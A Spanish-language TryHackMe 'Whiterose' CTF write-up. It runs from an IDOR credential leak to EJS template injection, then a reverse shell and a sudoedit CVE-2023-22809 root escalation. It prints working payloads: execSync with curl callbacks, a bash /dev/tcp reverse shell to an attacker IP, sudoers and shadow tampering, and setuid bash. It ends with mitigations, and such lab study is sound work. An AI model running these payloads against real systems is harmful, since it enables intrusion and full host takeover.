# Whiterose — TryHackMe Writeup

![Portada](./Imagenes/1%20Banner%20sala%20completada.png)

## Metadata

| Campo | Valor |
| --- | --- |
| Plataforma | TryHackMe |
| Sala | Whiterose |
| Dificultad | Easy |
| Vector inicial | IDOR en `/messages/?c=N` → creds de admin → SSTI (EJS `outputFunctionName`) → RCE |
| Vector de escalada | CVE-2023-22809 (sudoedit 1.9.12p1) vía `EDITOR="vi -- /etc/sudoers"` → sudoers → root |
| Flags | `user.txt` ✓ / `root.txt` ✓ |
| Herramientas | nmap, curl, nc, ffuf, openssl, vi, bash `/dev/tcp` |

---

## 1. Resumen ejecutivo

Whiterose es una máquina temática de *Mr. Robot* con una app Express (EJS) detrás de nginx 1.14.0 en `admin.cyprusbank.thm`. El acceso inicial combina dos fallos: un **IDOR** en `/messages/?c=N` que permite leer conversaciones ajenas — el chat admin del canal `c=9` filtra las credenciales de la admin **Gayle Bev** en texto plano — y una **Server-Side Template Injection (SSTI)** en el form de `/settings`: el body del POST se pasa a las opciones del engine EJS, y la clave `settings[view options][outputFunctionName]` (parseada por `qs` como objeto anidado) permite inyectar JavaScript arbitrario dentro de la función compilada del template. El payload `x;process.mainModule.require('child_process').execSync('bash -c \'/bin/bash -i >& /dev/tcp/192.168.133.193/4444 0>&1\'');//` (con `192.168.133.193` = IP de Kali en la VPN de THM) produce una reverse shell como el usuario `web` (uid 1001). La escalada a root llega vía **CVE-2023-22809**: `web` tiene `(root) NOPASSWD: sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm` con sudo 1.9.12p1, y `sudoedit` ejecuta `$EDITOR`/`SUDO_EDITOR` + los archivos de la regla como root sin validar los argumentos del editor. Forzando `EDITOR="vi -- /etc/sudoers"` se abre `/etc/sudoers` como root dentro de vi, se reemplaza la línea de la regla por `web ALL=(root) NOPASSWD: ALL`, y `sudo su` da root directo.

---

## 2. Recon & Enumeración

### 2.1 Escaneo de puertos

Primer paso estándar: descubrir la superficie de ataque. El escaneo va contra `whiterose.thm`, el dominio de la máquina:

```bash
# Escaneo rápido de puertos comunes + versiones + scripts por defecto
nmap -sC -sV whiterose.thm
```

![Resultado de nmap](./Imagenes/2%20Escaneo%20con%20Nmap%20sobre%20dominio%20inicial.png)

Resultado:

| Puerto | Servicio | Observación |
| --- | --- | --- |
| 22 | SSH | OpenSSH — sin credenciales, descartado de entrada |
| 80 | HTTP | nginx/1.14.0 (Ubuntu) |

### 2.2 Error de DNS al acceder → primera entrada en `/etc/hosts`

Al abrir `http://whiterose.thm` en el navegador, la app responde con un **error de resolución DNS para `cyprusbank.thm`**: el sitio se sirve bajo ese dominio (el vhost de nginx y la configuración de la app apuntan a `cyprusbank.thm`), pero la máquina de THM no lo resuelve por DNS. Hay que mapearlo a mano en Kali — de a poco, según lo que se va descubriendo:

```text
10.64.158.58  whiterose.thm cyprusbank.thm
```

- La IP va primero; después los nombres (alias) que deben resolver a ella: el dominio de la máquina y el dominio real de la app.
- El subdominio `admin.cyprusbank.thm` se sumará a esta línea más adelante, cuando el fuzz de subdominios lo revele.

### 2.3 Fuzzing de endpoints en `cyprusbank.thm`

Con el dominio ya resuelto, se fuzzean las rutas del sitio con ffuf y el wordlist `directory-list-2.3-small` de DorkTheFarm/dirbuster:

```bash
# Fuzz de directories/pages con ffuf:
#   -u http://cyprusbank.thm:80/FUZZ -> posición de la palabra del wordlist en la URL
#   -w directory-list-2.3-small.txt  -> wordlist clásico de directories (dirbuster)
#   -ic                              -> ignorar comentarios dentro de la wordlist
ffuf -u http://cyprusbank.thm:80/FUZZ -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -ic
```

![Fuzz de endpoints en cyprusbank.thm](./Imagenes/3%20Fuzzeo%20contra%20el%20dominio%20principal.png)

Resultado: **nada relevante**. El dominio raíz solo sirve el sitio default; no aparece ningún panel ni ruta interesante. Ese comportamiento vacío es justamente lo que hace pivotar la estrategia: si el dominio raíz no expone nada, la app debe vivir en **otro vhost** → hay que fuzzear subdominios.

### 2.4 Fuzzing de subdominios (vhost fuzz)

Fuzz de vhosts inyectando el nombre en el header `Host` contra `whiterose.thm` (el dominio resuelto en `/etc/hosts`), con el wordlist de subdominios de SecLists:

```bash
# Vhost fuzz con ffuf:
#   -u http://whiterose.thm             -> se ataca por el hostname (resuelto vía /etc/hosts)
#   -H "Host: FUZZ.cyprusbank.thm"      -> el nombre fuzzeado se inyecta en el header Host:
#                                          se fuzzes subdominios de cyprusbank.thm, el
#                                          dominio real de la app
#   -w subdomains-top1million-5000.txt  -> wordlist de subdominios comunes
#   -fs 57                   -> filtra hits de 57 bytes: tamaño medido en una corrida
#                               previa SIN -fs, para saber qué respuestas filtrar
#   -of csv -o vhosts.csv    -> salida en CSV para revisar los hallazgos cómodamente
ffuf -u http://whiterose.thm -H "Host: FUZZ.cyprusbank.thm" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 57 -of csv -o vhosts.csv
```

![Fuzz de subdominios con ffuf](./Imagenes/4%20Fuzzeo%20de%20subdominios.png)

Hallazgo: existe el subdominio **`admin`**. Como la app corre bajo `cyprusbank.thm`, el panel se accede vía `admin.cyprusbank.thm` — se agrega a la línea de `/etc/hosts`:

```text
10.64.158.58  whiterose.thm cyprusbank.thm admin.cyprusbank.thm
```

> **Nota:** el `-fs 57` no se eligió a ojo: en una corrida de prueba sin filtro se observó que las respuestas "no-admin" devuelven 57 bytes, y se filtraron por ese tamaño.

### 2.5 Fuzzing de endpoints del panel (`admin.cyprusbank.thm`)

Con el vhost del panel identificado, se fuzzean sus rutas internas con ffuf y el wordlist `raft-medium-words` de SecLists:

```bash
# Fuzz de endpoints con ffuf:
#   -u ... /FUZZ      -> posición de la palabra del wordlist en la URL
#   -w raft-medium... -> wordlist de páginas/directorios comunes
#   -ic               -> ignorar comentarios
#   -fs 28            -> filtrar respuestas de 28 bytes (las 404 cortas del sitio)
ffuf -u http://admin.cyprusbank.thm/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-words.txt -ic -fs 28
```

![Fuzz de endpoints con ffuf](./Imagenes/5%20Fuzzeo%20contra%20el%20subdominio%20admin.png)

Hallazgos: el análisis revela las rutas internas del panel — entre ellas **`/messages`**, **`/search`** y **`/settings`** (esta última, la que termina siendo el vector de SSTI, no aparece enlazada para usuarios sin permisos).

> **Nota:** el panel admin vive en el vhost `admin.cyprusbank.thm`, **no** en `admin.whiterose.thm`. Un intento contra el dominio equivocado devuelve el sitio incorrecto o nada.

### 2.6 Acceso inicial como Olivia Cortez

Las credenciales del enunciado de la sala (formato `username:password`) funcionan:

- `Olivia Cortez` / `REDACTED` — cliente común (credenciales del enunciado de la sala).

![Panel de login de Cyprus Bank](./Imagenes/6%20Panel%20de%20login%20de%20Cyprus%20Bank.png)

![Login de Olivia Cortez](./Imagenes/7%20Sesion%20iniciada%20como%20Olivia%20Cortez.png)

Con esta sesión se observa: dashboard de cliente, `/messages/?c=N` (chats), `/search` (búsqueda de clientes) — pero **sin** `/settings` ("You don't have permissions to view this page"). Hace falta un usuario con permisos de staff/admin.

---

## 3. FASE 1 — IDOR → credenciales de admin

### 3.1 Enumeración de conversaciones

Con la sesión de Olivia, se navega a `/messages/?c=N` directamente desde el navegador. El endpoint devuelve el contenido de la conversación N **sin validar ownership**: se itera el parámetro `c` manualmente y cada valor carga un chat distinto.

![Iteración de mensajes](./Imagenes/8%20Chat%20con%20credenciales%20filtradas.png)

- `c=1..9` devuelven conversaciones distintas (tamaños entre 2023 y 3031 bytes; el mayor corresponde a `c=9`).
- `c≥10` hace fallback al canal 9 (mismo tamaño 3031) → hay exactamente 9 chats reales.
- En el canal **`c=9`** aparece un chat interno de staff donde **Gayle Bev** deja su password en texto plano — esas son las creds de admin que se usarán para el login.

Causa raíz: *Broken Access Control* — el IDOR no chequea que el usuario logueado sea parte de la conversación.

### 3.2 Login como admin con password de caracteres especiales

La password tiene `]@!;:` — caracteres que rompen el form-urlencoding si se mandan crudos. Solución: URL-encoding manual del value en `--data`:

```bash
curl -s -i -c jar_gayle.txt -X POST http://admin.cyprusbank.thm/login \
  --data 'username=Gayle+Bev&password=REDACTED'
```

Desglose del encoding manual:

- Los caracteres que **sí** obligan a codificar son: `]` → `%5D`, `@` → `%40`, `!` → `%21`, `;` → `%3B`, `:` → `%3A`.
- `+` en `username=Gayle+Bev` — el espacio de form-urlencoding.
- `-c jar_gayle.txt` — guarda la cookie de sesión (`connect.sid`) para reutilizarla.

![Login de Gayle Bev](./Imagenes/9%20Login%20como%20Gayle%20Bev%20mediante%20curl.png)

Con la sesión de Gayle, `/settings` **sí** carga: form para cambiar la password de cualquier cliente.

---

## 4. FASE 2 — SSTI en EJS → RCE como `web`

### 4.1 Fingerprinting del engine (romper el request a propósito)

Con la sesión de Gayle, `/settings` carga el form de cambio de password. Ante un form que guarda y refleja valores del request, las hipótesis naturales son **XSS almacenado** o **SSTI**. Para distinguirlas, se **"rompe" el request a propósito**: el POST requiere el field `password`; omitirlo a mano con curl fuerza un error que revela información del stack del server:

```bash
# POST sin password -> stack trace que revela el engine
curl -s -b jar_gayle.txt -X POST http://admin.cyprusbank.thm/settings \
  --data 'name=Terry+Colby'
```

![Stack trace con EJS](./Imagenes/10%20Stack%20trace%20de%20EJS.png)

Fragmento clave del trace:

```text
at Template.compile (/home/web/app/node_modules/ejs/lib/ejs.js:662:12)
at Object.compile (/home/web/app/node_modules/ejs/lib/ejs.js:396:16)
at View.exports.renderFile [as engine] (/home/web/app/node_modules/ejs/lib/ejs.js:489:10)
```

**Confirmado: Express + EJS**, con la app montada en `/home/web/app` y los templates en `/home/web/app/views/`. La técnica es clásica: cuando un endpoint valida campos, provocar el error que expone el stack trace es la forma más rápida de fingerprinting del stack (framework, engine, rutas del filesystem).

### 4.2 Confirmación de reflexión (y el primer error)

Cambiar la password de cualquier cliente funciona y el valor se refleja en la respuesta:

```bash
curl -s -b jar_gayle.txt -X POST http://admin.cyprusbank.thm/settings \
  --data 'name=Terry+Colby&password=password123'
# -> "Password updated to 'password123'"
```

![Cambio de contraseña de un usuario al azar](Imagenes/11%20Cambio%20de%20contraseña%20de%20un%20usuario.png)

**Intento fallido #1 — payload directo en `password`:**

```bash
curl -i -b jar_gayle.txt -X POST http://admin.cyprusbank.thm/settings \
  --data 'name=Terry+Colby&password=%25%251%22%29%3Bprocess.mainModule.require%28%27child_process%27%29.execSync%28%27curl+192.168.133.193%3A4444%27%29%3B%2F%2F'
```

Resultado: el payload se guardó literal y se reflejó **HTML-escapado**:

```text
Password updated to '%%1&#34;);process.mainModule.require(&#39;child_process&#39;).execSync(&#39;curl 192.168.133.193:4444&#39;);//'
```

**Diagnóstico:** el campo `password` pasa por `<%= %>` de EJS, que **escapa** y nunca re-evalúa. Un campo que refleja no es un campo que ejecuta. Descartado `password` como vector.

**De dónde sale el vector real:** si el handler renderiza usando el body del request (patrón típico de Express: `res.render('settings', req.body)` o algo equivalente), Express pasa ese objeto como **opciones del engine de render**. El parseo de `qs` transforma cualquier clave con brackets — `settings[view options][outputFunctionName]` → `{ settings: { 'view options': { outputFunctionName: '...' } } }` — en objeto anidado que termina en la configuración interna de EJS. Es decir: el vector no es un *campo del form*, son las **opciones del motor de templates**.

### 4.3 El vector: `settings[view options][outputFunctionName]`

**Cómo se elige la clave:** con EJS confirmado, se investiga qué payloads de SSTI aplican a este engine. El vector canónico en EJS es la opción **`outputFunctionName`**: EJS toma el template y **genera una función JavaScript en runtime**, cuyo nombre sale de esa opción. Si en vez de un nombre se mete **código JS**, ese código queda dentro del cuerpo de la función generada y **se ejecuta en cada render**.

La estructura de la clave se deduce de cómo Express mapea el body a las opciones de render: el form se llama `settings`, y el parseo de `qs` convierte `settings[view options][outputFunctionName]` en `{ settings: { 'view options': { outputFunctionName: '...' } } }` — un objeto anidado que llega directo a las opciones del engine.

Payload conceptual:

```js
var __output = "";
var NOMBRE = function(...){ ...template... }
```

Con `NOMBRE = x;CODIGO;//`:

- `x` completa la variable esperada.
- `;` cierra la sentencia y arranca el código propio.
- `CODIGO` corre en cada render.
- `//` comenta el `= function(...)` que EJS pega después.

### 4.4 Intento fallido #2 — el newline del heredoc

Primer envío real del payload por el field correcto:

```bash
cat > ofn.txt <<'EOF'
x;process.mainModule.require('child_process').execSync('curl 192.168.133.193:4444');//
EOF

curl -i -b jar_gayle.txt -X POST http://admin.cyprusbank.thm/settings \
  --data-urlencode 'name=Terry Colby' \
  --data-urlencode 'password=b' \
  --data-urlencode 'settings[view+options][outputFunctionName]@ofn.txt'
```

Respuesta:

```text
SyntaxError: Unexpected token '=' in /home/web/app/views/settings.ejs while compiling ejs
```

**Diagnóstico:** el heredoc (`<<'EOF'`) agrega un **newline final**. El `//` comenta solo **hasta el salto de línea**; el `= function(input)...` de la línea siguiente queda descomentado → error de sintaxis. La inyección sí entró (el error ocurre en `new Function`, es decir, el código llegó al cuerpo de la función compilada) — solo el cierre estaba roto por un carácter invisible. De hecho, este `SyntaxError` es la **señal de que el vector funciona**: el error ocurre al compilar el template con la clave inyectada, prueba de que `outputFunctionName` llegó a EJS.

**Fix:** recortar el newline final:

```bash
printf '%s' "$(cat ofn.txt)" > ofn.txt
# Verificar: debe terminar en ;// sin línea extra
cat -A ofn.txt
```

- `$(cat ofn.txt)` — la sustitución recorta newlines finales automáticamente.
- `printf '%s'` reescribe el contenido sin agregar ninguno.

### 4.5 RCE confirmada (callback con curl)

```bash
cat > ofn.txt <<'EOF'
x;process.mainModule.require('child_process').execSync('curl 192.168.133.193:4444');//
EOF
printf '%s' "$(cat ofn.txt)" > ofn.txt

nc -lvnp 4444
```

```bash
curl -i -b jar_gayle.txt -X POST http://admin.cyprusbank.thm/settings \
  --data-urlencode 'name=Terry Colby' \
  --data-urlencode 'password=b' \
  --data-urlencode 'settings[view+options][outputFunctionName]@ofn.txt'
```

El listener recibe la conexión del server:

```text
Connection received on 10.64.158.58 58088
GET / HTTP/1.1
Host: 192.168.133.193:4444
User-Agent: curl/7.58.0
```

**RCE confirmada: `execSync` ejecuta `curl` dentro del server.**

Desglose del payload ganador:

- `x;` — completa la declaración que EJS generó antes del value.
- `process.mainModule.require('child_process')` — obtiene el módulo de procesos del Node del server.
- `.execSync('...')` — ejecuta el comando en el server (bloqueante).
- `curl 192.168.133.193:4444` — callback hacia el listener → prueba de ejecución.
- `//` — comenta el resto de la función generada.

---

## 5. FASE 3 — Reverse shell como `web`

### 5.1 Intentos fallidos de reverse shell

**Intento fallido #3 — puerto 4445:**

```bash
nc -lvnp 4445

cat > shell2.txt <<'EOF'
x;process.mainModule.require('child_process').execSync('bash -c "/bin/bash -i >& /dev/tcp/192.168.133.193/4445 0>&1"');//
EOF
printf '%s' "$(cat shell2.txt)" > shell2.txt

curl -i -b jar_gayle.txt -X POST http://admin.cyprusbank.thm/settings \
  --data-urlencode 'name=Terry Colby' \
  --data-urlencode 'password=b' \
  --data-urlencode 'settings[view+options][outputFunctionName]@shell2.txt'
```

Resultado: `504 Gateway Time-out`, sin conexión en el nc.

**Diagnóstico con test de aislamiento:** payload mínimo de curl contra el mismo puerto 4445:

```bash
cat > probe.txt <<'EOF'
x;process.mainModule.require('child_process').execSync('curl 192.168.133.193:4445');//
EOF
printf '%s' "$(cat probe.txt)" > probe.txt
```

El 504 igual, sin conexión. Pero el puerto **4444 sí había funcionado** para el callback de curl. Conclusión: **filtro selectivo de puerto** en la ruta server→Kali — 4444 pasa, 4445 no (a verificar en cada arranque: puede ser un filtro de la sala o algo transitorio de la sesión). Lección: reusar el puerto ya probado.

**Intento fallido #4 — `/dev/tcp` evaluado por dash:**

```bash
cat > rev.txt <<'EOF'
x;process.mainModule.require('child_process').execSync('/bin/bash -i >& /dev/tcp/192.168.133.193/4444 0>&1');//
EOF
printf '%s' "$(cat rev.txt)" > rev.txt
```

Respuesta del server (500 con stack trace):

```text
Command failed: /bin/bash -i >& /dev/tcp/192.168.133.193/4444 0>&1
/bin/sh: 1: Syntax error: Bad fd number
```

**Diagnóstico:** `execSync` ejecuta el comando vía `/bin/sh -c`, y el `/bin/sh` de Ubuntu es **dash**, que **no soporta `/dev/tcp`** (feature de bash). El redirect lo evalúa dash → `Bad fd number`. El binario que invoca el payload no es el que escribe el redirect: hay que forzar bash **dentro** del comando.

### 5.2 Killshot: reverse shell con bash explícito

```bash
cat > rev.txt <<'EOF'
x;process.mainModule.require('child_process').execSync('bash -c \'/bin/bash -i >& /dev/tcp/192.168.133.193/4444 0>&1\'');//
EOF
printf '%s' "$(cat rev.txt)" > rev.txt

nc -lvnp 4444
```

```bash
curl -i -b jar_gayle.txt -X POST http://admin.cyprusbank.thm/settings \
  --data-urlencode 'name=Terry Colby' \
  --data-urlencode 'password=b' \
  --data-urlencode 'settings[view+options][outputFunctionName]@rev.txt'
```

Desglose:

- `bash -c '...'` — el `/bin/sh` de Node lanza bash, y **bash** evalúa el redirect `/dev/tcp` adentro.
- `/bin/bash -i` — shell interactiva.
- `>& /dev/tcp/192.168.133.193/4444` — bash abre el socket TCP saliente hacia el attacker.
- `0>&1` — stdin por el mismo fd → interactividad bidireccional.
- `\'` — comillas simples escapadas dentro del string JS de un comando envuelto en single quotes de sh.

Resultado:

```text
Connection received on 10.64.158.58 38792
bash: cannot set terminal process group (1302): Inappropriate ioctl for device
bash: no job control in this shell
web@cyprusbank:~/app$
```

### 5.3 Estabilización del TTY

```bash
# Dentro de la reverse shell:
python3 -c 'import pty; pty.spawn("/bin/bash")'
# En Kali (shell colgada, Ctrl+Z para suspender el nc):
stty raw -echo; fg
# Dentro de la shell estabilizada:
export TERM=xterm
```

- `pty.spawn("/bin/bash")` — pseudo-terminal completo: job control, Ctrl-C, edición de línea.
- `stty raw -echo` — el terminal local pasa bytes crudos sin eco → Ctrl-C y flechas funcionan.
- `fg` — trae el nc al frente.

![Reverse shell como web](./Imagenes/12%20Reverse%20shell%20como%20web.png)

---

## 6. FASE 4 — Flag de usuario

```bash
ls -la ~
cat ~/user.txt
```

![user.txt](./Imagenes/13%20Bandera%20user%20encontrada.png)

Flag de usuario capturada como `web` (uid 1001).

---

## 7. FASE 5 — Escalada a root vía CVE-2023-22809

### 7.1 Enumeración de privilegios

```bash
sudo -l
id
groups
```

![sudo -l](./Imagenes/14%20Reconocimiento%20de%20permisos%20de%20usuario%20web.png)

```text
User web may run the following commands on cyprusbank:
    (root) NOPASSWD: sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm
```

- `web` (uid 1001, sin grupos adicionales ni pertenencia a root), pero `sudoedit` como root **sin contraseña** sobre una ruta fija.
- Verificación de versión: `sudo --version | head -1` → **1.9.12p1** → CVE-2023-22809 aplica (sudo ≤ 1.9.12p1).

**Razonamiento hacia la CVE:** con estos dos datos en la mano — regla `NOPASSWD: sudoedit <ruta>` + versión 1.9.12p1 — se investiga qué CVE conocido afecta a `sudoedit` en esa versión. El match es **CVE-2023-22809**: sudo ≤ 1.9.12p1 arma el comando `sudoedit` como `$EDITOR archivo1 archivo2...` **sin validar los argumentos que trae el editor** (`--`, `-c`, etc.). Como el editor se elige desde una variable de entorno (`EDITOR`/`SUDO_EDITOR`) y la regla da `sudoedit` sin password sobre una ruta fija, el editor es 100% controlable → **ejecución arbitraria de comandos como root** (`sh -c 'cmd'`, o `vi -- /etc/shadow` para editar shadow directo).

### 7.2 Mecanismo de la vulnerabilidad

`sudoedit` no es un editor: arma el comando `$EDITOR archivo1 archivo2...` y lo ejecuta como root. **Nadie valida qué editor elegís.** Con `vi -- /etc/shadow`:

```bash
vi -- /etc/shadow /etc/nginx/sites-available/admin.cyprusbank.thm
```

`vi` abre dos buffers: el `--` termina las opciones de vi y `/etc/shadow` queda como **primer archivo** (el que se edita como root), el nginx como segundo.

### 7.3 Intentos fallidos durante la escalada

**Intento fallido #5 — hash corrupto por paste en vi:**

```bash
sudo EDITOR="vi -- /etc/shadow" sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm
```

Dentro de vi, al reemplazar el hash de root con el generado por `openssl passwd -6`, el paste insertó saltos de línea en medio del hash:

```text
root:$6$REDACTEDSALT$REDACTEDHASHPARA...
MITADECORTADA...
```

**Diagnóstico:** shadow exige el campo completo en **una sola línea**; el `\n` lo parte en dos registros → `su` lee solo la primera mitad del hash y la interpreta como inválida. Además el archivo quedó con `::::` al final (cuatro `:` en vez de los tres que pide el formato shadow, dejando un campo vacío extra). El paste desde un terminal remoto es traicionero para strings largos.

**Intento fallido #6 — setuid bash con `sudo sudoedit` (prefijo redundante):**

```bash
sudo SUDO_EDITOR="sh -c 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'" sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm
```

Resultado:

```text
sudo: sudoedit doesn't need to be run via sudo
-rwsr-sr-x  1 web  web  1.1M Dec 28 14:06 rootbash
```

**Diagnóstico (dos fallos):**

1. El prefijo `sudo` delante de `sudoedit` hace que sudo ya haya escalado y sudoedit corra el editor con el uid **real** (`web`) → el `cp` lo hizo `web`.
2. `cp` **sobre un archivo existente no cambia el dueño** — el rootbash del intento anterior (creado como `web`) conserva `web:web` aunque el contenido sea nuevo.

**Intento fallido #7 — one-liner `SUDO_EDITOR=sh -c` corrompido por la pty:**

Primera variante: un solo comando, sin editor interactivo. El editor `sh -c` corre con uid `web` (no escala) y no puede escribir el sudoers:

```bash
SUDO_EDITOR="sh -c 'printf \"web ALL=(root) NOPASSWD: ALL\n\" >> /etc/sudoers'" sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm
```

```text
uid=1001(web) gid=1001(web) groups=1001(web)
/tmp/kill.sh: 2: /tmp/kill.sh: cannot create /etc/sudoers: Permission denied
uid=1001(web) gid=1001(web) groups=1001(web)
sudoedit: /etc/nginx/sites-available/admin.cyprusbank.thm unchanged
```

Segunda variante: toda la invocación volcada a un archivo vía heredoc (para que la línea larga no pase por la pty). La pty igual corrió el contenido:

```bash
cat > /tmp/ks.sh << 'EOF'
SUDO_EDITOR="sh /tmp/kill.sh" sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm
EOF
sh /tmp/ks.sh
```

Resultado (línea truncada por la terminal, tal cual se veía):

```text
bank.thmDITOR="sh /tmp/kill.sh" sudoedit /etc/nginx/sites-available/admin.cyprusb
> EOF
uid=1001(web) gid=1001(web) groups=1001(web)
/tmp/kill.sh: 2: /tmp/kill.sh: cannot create /etc/sudoers: Permission denied
uid=1001(web) gid=1001(web) groups=1001(web)
cat: /etc/sudoers: Permission denied
sudoedit: /etc/nginx/sites-available/admin.cyprusbank.thm unchanged
```

**Diagnóstico (dos causas):**

1. **La pty corrompe cualquier línea larga, incluso dentro de heredocs.** El propio heredoc salió partido: `bank.thmDITOR="sh /tmp/kill.sh" sudoedit /etc/nginx/sites-available/admin.cyprusb` — se comió el medio de la línea (`SUDO_EDITOR` quedó como `DITOR`, `sites-available` truncado a `admin.cyprusb`). El `sh` del editor recibió basura y el redirect `>> /etc/sudoers` se perdió → `cannot create /etc/sudoers: Permission denied`.
2. **El editor corrió como `web`, no como root.** `sudoedit` con regla `(root) NOPASSWD: sudoedit` debería escalar el editor a root, pero acá el `sh -c` corrió con `uid=1001(web)`. Anomalía sin resolver en el entorno de la pty; se esquiva con la vía canónica del CVE.

**Regla deducida:** en una shell remota con pty, nada largo sobrevive al paste (tampoco de forma confiable dentro de heredocs) — la estrategia ganadora es **archivos cortos + edición interactiva**.

**Resolución:** volver al path canónico del CVE con **vi interactivo** apuntando directo a `/etc/sudoers` (killshot de 7.4): el editor abre el archivo como root, la edición se hace con comandos de vi cortos, y la línea a escribir (`web ALL=(root) NOPASSWD: ALL`) es tan corta que la pty no la corrompe.

### 7.4 Killshot: `EDITOR="vi -- /etc/sudoers"` + edición de la regla

Se fija el editor (asignación inline, equivalente a exportarlo) apuntando directo a `/etc/sudoers` (el archivo que la regla da como editable) y se invoca `sudoedit`:

```bash
EDITOR="vi -- /etc/sudoers" sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm
```

![Exportar EDITOR](./Imagenes/15%20Exportar%20variable%20EDITOR.png)

Desglose:

- `EDITOR=...` — la variable que sudoedit usa para elegir el editor (CVE-2023-22809: no se valida).
- `vi -- /etc/sudoers` — el `--` termina las opciones de vi y `/etc/sudoers` queda como **primer archivo**: el que se edita **como root** vía la regla NOPASSWD.
- `sudoedit /etc/nginx/...` — la ruta que la regla exige; corre como root y arrastra al editor.

Dentro de vi, se reemplaza la línea de la regla:

1. `/sudoedit` + Enter — búsqueda: ubica la línea `(root) NOPASSWD: sudoedit /etc/nginx/sites-available/admin.cyprusbank.thm`.
2. `cc` — borra la línea y entra en modo insert.
3. Se escribe: `web ALL=(root) NOPASSWD: ALL`
4. `Esc` + `:x` — guarda y sale.

![Edición de la regla en /etc/sudoers](./Imagenes/16%20Modificar%20regla%20de%20sudo%20para%20usuario%20web.png)

Verificación y entrada:

```bash
sudo su
whoami
```

```bash
cat /root/root.txt
```

![root.txt](./Imagenes/17%20Shell%20como%20root%20y%20bandera%20obtenida.png)

---

## 8. Análisis post-explotación

### 8.1 Causa raíz

Cuatro eslabones, cuatro causas raíz:

1. **IDOR en `/messages/?c=N`:** el endpoint devuelve la conversación pedida sin validar ownership. *Broken Access Control* de manual — iterar `c=1..N` y leer chats ajenos, incluido el chat interno de staff con la password de admin en texto plano.
2. **SSTI en `/settings`:** el handler pasa el body del request a las opciones del engine EJS (`res.render` con `req.body`/qs nesting). Confiar en el request para parámetros de configuración del motor de templates = código arbitrario en la función compilada.
3. **CVE-2023-22809:** sudo ≤ 1.9.12p1 arma `sudoedit` como `$EDITOR archivos...` sin validar que el editor traiga argumentos propios (`--`, `-c`). `EDITOR=vi -- /etc/shadow` o `SUDO_EDITOR=sh -c` = edición/ejecución arbitraria como root.
4. **Regla sudoedit:** `(root) NOPASSWD: sudoedit <ruta>` con editor controlable = puerta a root de fábrica.

### 8.2 Alternativas que existieron

- **NoSQL injection en `/search`** (`name[$ne]=x` → `name%5B%24ne%5D=x`): dump de todos los usuarios, incluidos staff no listados en la tabla de clientes. Innecesario tras el IDOR, pero válido.
- **XSS almacenado** en el form de settings (vector alternativo del writeup original): menos limpio que SSTI para RCE.
- **`EDITOR=vi -- /etc/shadow`** (ruta canónica del CVE): funciona, pero exige editar shadow a mano con un hash de ~100 caracteres — propenso a errores de paste. La variante elegida (`EDITOR="vi -- /etc/sudoers"` + reemplazo de la regla) gana: edición interactiva de una línea cortísima (`web ALL=(root) NOPASSWD: ALL`), cero hashes, cero strings largos que la pty corrompa.
- **One-liner `SUDO_EDITOR=sh -c 'printf ... >> /etc/sudoers'`** (edición no interactiva del sudoers): válido en papel, pero la línea larga se corrompe en la pty del reverse shell (intento fallido #7). Fix si se usa: volcar la invocación entera a un archivo vía heredoc y ejecutar `sh archivo`.
- **Setuid bash** (`cp /bin/bash /tmp/rootbash; chmod 4755` + `-p`): primitivo válido si el editor corre como root y el archivo destino no existe (borrarlo antes: `rm -f`).
- **Node relay como reverse shell** (`require('net').createConnection(...)` + `spawn` con `stdio: inherit`): cero dependencias de bash/`/dev/tcp`, útil cuando el sh de destino es dash.
- **`python3 -c` socket+subprocess**: misma idea vía Python, dependiente de python3 instalado.

### 8.3 Mitigación

**Aplicación (Express/EJS):**

- No pasar `req.body` a las opciones del engine: hardcodear `outputFunctionName` y opciones de EJS en el código.
- Whitelistear los campos del form (`name`, `password`) antes del render.
- Sanitizar el parseo de qs: restringir claves anidadas (`settings[...]`) o deshabilitar el deep nesting (`qs` con `allowPrototypes: false` y parseo manual).

**Acceso y credenciales:**

- Creds de staff en chats internos: cifrar logs de conversación, no guardar passwords en texto plano en canales de mensajería.
- Passwords de admin random largos, y rotación.

**Host / sudo:**

- Actualizar sudo a **≥ 1.9.13p1** (parche de CVE-2023-22809: valida que EDITOR/SUDO_EDITOR no traigan argumentos propios).
- Forzar el editor en sudoers: `Defaults editor=/usr/bin/nano` + bloquear `env_keep` de EDITOR/SUDO_EDITOR/VISUAL.
- Monitorear cambios en `/etc/sudoers` y aparición de binarios setuid (`chmod 4755 /tmp/rootbash` es un movimiento que un EDR alerta).

**Red:**

- Egress filtering en la víctima: salida solo a puertos necesarios; el callback a puerto arbitrario del attacker (4444) debería caer.

---

## 9. Cheat sheet de comandos

| Fase | Comando | Propósito |
| --- | --- | --- |
| Recon | `nmap -sC -sV whiterose.thm` | Superficie: 22 SSH, 80 nginx |
| Recon | `/etc/hosts`: `10.64.158.58 whiterose.thm cyprusbank.thm` | Resolver el dominio de la app (error de DNS al navegar) |
| Recon | `ffuf -u http://cyprusbank.thm:80/FUZZ -w directory-list-2.3-small.txt -ic` | Sin hallazgos relevantes → pivot a subdominios |
| Recon | `ffuf -u http://whiterose.thm -H "Host: FUZZ.cyprusbank.thm" -w subdomains-top1million-5000.txt -fs 57 -of csv -o vhosts.csv` | Vhost fuzz → descubre `admin` |
| Recon | `ffuf -u http://admin.cyprusbank.thm/FUZZ -w raft-medium-words.txt -ic -fs 28` | Endpoints ocultos del panel admin |
| Acceso | `curl -c jar_olivia.txt -X POST .../login --data 'username=Olivia+Cortez&password=REDACTED'` | Login cliente |
| IDOR | `curl -s -b jar_olivia.txt ".../messages/?c=9"` | Chat admin → creds de Gayle Bev |
| Login admin | `curl -c jar_gayle.txt -X POST .../login --data 'username=Gayle+Bev&password=REDACTED'` | Login admin (encoding manual) |
| Fingerprint | `curl -s -b jar_gayle.txt -X POST .../settings --data 'name=Terry+Colby'` | Stack trace → EJS confirmado |
| SSTI/RCE | `curl -b jar_gayle.txt -X POST .../settings --data-urlencode 'settings[view+options][outputFunctionName]@ofn.txt' ...` | Inyección `outputFunctionName` |
